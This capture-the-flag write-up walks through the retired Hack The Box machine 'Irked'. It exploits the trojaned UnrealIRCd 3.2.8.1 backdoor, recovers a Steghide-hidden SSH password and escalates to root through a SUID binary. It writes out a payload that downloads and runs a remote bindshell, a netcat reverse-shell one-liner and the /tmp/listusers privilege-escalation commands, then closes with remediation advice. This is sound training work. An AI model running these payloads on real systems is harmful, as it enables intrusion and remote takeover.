# Hack The Box — Irked

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Debian 8 "Jessie")
**Target IP:** 10.10.10.117
**Skills:** UnrealIRCd 3.2.8.1 trojaned-source backdoor (CVE-2010-2075), steganography (Steghide) credential extraction, SUID-binary privilege escalation via an unvalidated hardcoded file path
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Irked's entire foothold rests on a single, historically significant vulnerability: a trojaned release of UnrealIRCd that ships with a built-in command-execution backdoor baked directly into its protocol handling. A hidden file and an image hosted on the box's otherwise-empty website lead to a Steghide-protected password for a low-privilege SSH account, and privilege escalation comes from a custom SUID binary that blindly executes a hardcoded, attacker-writable path.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | HTTP |
| 111 | rpcbind |
| 6697 | ircs (UnrealIRCd) |
| 8067 | UnrealIRCd (secondary listener) |
| 65534 | unknown/irc |

Nmap's service detection names the IRC daemon directly as **UnrealIRCd**, which is the single most important finding in the entire scan — this exact daemon name is tied to one of the more famous backdoor incidents in IRC server history.

### Web enumeration
Port 80 shows only a large emoji image with text referencing "IRC is almost working!" — not much on its own, but the image itself becomes relevant again later.

## Initial Access

**Technique: UnrealIRCd 3.2.8.1 backdoored source distribution (CVE-2010-2075)**

Between November 2009 and June 2010, the official UnrealIRCd 3.2.8.1 source archive distributed from the project's own download server was **replaced by an attacker with a modified (trojaned) version** containing a deliberately inserted backdoor — not a bug in the legitimate code, but a supply-chain compromise of the distributed package itself. The backdoor works by having the IRC daemon check every line it receives on its listening socket for the literal two-character prefix `AB`; if found, instead of treating the rest of the line as an IRC protocol command, the daemon passes everything after that prefix directly to the system shell and executes it. Because this check happens at the raw socket level before any actual IRC authentication or protocol parsing takes place, it requires no valid IRC session, registered nickname, or credentials whatsoever.

A quick `searchsploit` against "UnrealIRCd" confirms this is the known vulnerability, returning both a Metasploit module and a standalone Perl PoC. Reading the Perl script's payload construction confirms the exact trigger syntax:
```perl
my $payload1 = 'AB; cd /tmp; wget http://packetstormsecurity.org/groups/synnergy/bindshell-unix -O bindshell; chmod +x bindshell; ./bindshell &';
```
Rather than running the pre-built exploit directly, the same primitive is reproduced manually with a plain `netcat` connection to confirm and control the exploitation step by step — starting with an easily-verifiable action (`ping`) and a packet-capture listener as independent confirmation that the command actually executed on the target, rather than trusting the connection alone:
```bash
tcpdump -ni tun0 icmp
```
```
nc 10.10.10.117 6697
AB; ping -c 2 10.10.14.54
```
ICMP traffic arriving in the `tcpdump` capture confirms command execution. Swapping the payload for a reverse shell:
```bash
nc -nlvp 9001
```
```
AB; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.14.54 9001 >/tmp/f
```
This lands a shell as the `ircd` service account — which, notably, does **not** have permission to read `user.txt`; only the user `djmardov` does, meaning a further pivot is still required.

**Technique: Steganography-protected credential recovery (Steghide)**

In the same directory as the (unreadable) user flag, a hidden file `.backup` contains a note hinting at steganography, along with what reads as a passphrase:
```
UPupDOWNdownLRlrBAbaSSss
```
(notably, the classic "Konami Code" sequence — a deliberate, memorable in-joke choice of passphrase by the box author). The only image encountered anywhere on the box so far is the emoji graphic from the website's homepage, making it the natural candidate to check. Downloading it and running Steghide — a tool that embeds/extracts hidden data inside image and audio files using the passphrase as both the extraction key and (in many Steghide-protected files) proof that the right file/password combination has been found — with the recovered passphrase:
```bash
steghide extract -sf irked.jpg -p UPupDOWNdownLRlrBAbaSSss
```
successfully extracts an embedded file, `pass.txt`, containing a password:
```
Kab6h+m+bbp2J:HG
```
This works directly for SSH login as `djmardov`:
```bash
ssh djmardov@10.10.10.117
```

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: SUID binary (`viewuser`) blindly executing a hardcoded, attacker-writable path**

Standard manual enumeration turns up nothing obviously useful, so `LinEnum.sh` is run to widen the search — and it flags a SUID-root binary that isn't part of any standard Linux distribution and has no entry in GTFOBins (GTFOBins only catalogs well-known system utilities, so a custom, box-specific binary like this one wouldn't be listed there even though it's just as exploitable once its behavior is understood):
```
/usr/bin/viewuser
```
Running it directly produces an error indicating it's attempting to execute a file that doesn't exist:
```
/tmp/listusers: No such file or directory
```
This is the vulnerability in full: the binary is set SUID-root (meaning it runs with root's privileges regardless of who invokes it), yet it calls out to a **hardcoded path in a world-writable directory (`/tmp`)** with no validation of that file's ownership, permissions, or even existence beforehand. Since any local user can create, own, and control the contents of `/tmp/listusers`, whatever is placed there executes with the SUID binary's root privileges the next time it's invoked — a classic "insecure helper script/path" privilege-escalation pattern.

Confirming the primitive works before going straight for a shell:
```bash
echo id > /tmp/listusers
chmod +x /tmp/listusers
/usr/bin/viewuser
```
The `id` command's output confirming execution as root validates the technique. Swapping the payload for an interactive shell:
```bash
echo bash > /tmp/listusers
/usr/bin/viewuser
```
This returns a shell as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| UnrealIRCd 3.2.8.1 backdoor (CVE-2010-2075) | A compromised, trojaned release of the official source archive embedded a raw command-execution backdoor triggered by a fixed string prefix | Verify software downloads against known-good checksums/signatures; immediately patch or replace any UnrealIRCd install matching the affected, backdoored release window |
| Sensitive data recoverable via steganography | A password was embedded in a publicly-hosted image using a weak, guessable (albeit memorable) passphrase | Never rely on steganography as the sole protection for credentials; if used at all, pair it with a genuinely strong, random passphrase and don't host the carrier file somewhere publicly reachable |
| SUID binary executing an unvalidated hardcoded path | `/usr/bin/viewuser` ran as root but invoked `/tmp/listusers` with no ownership/permission check, and `/tmp` is world-writable | Never have a SUID/root-privileged binary execute a path inside a world-writable directory; if an external helper script is unavoidable, place it in a root-owned, non-writable location and validate its permissions/ownership before execution |

## Tools Used
- Nmap
- Searchsploit (UnrealIRCd backdoor PoC reference)
- Netcat
- tcpdump
- Steghide
- LinEnum.sh
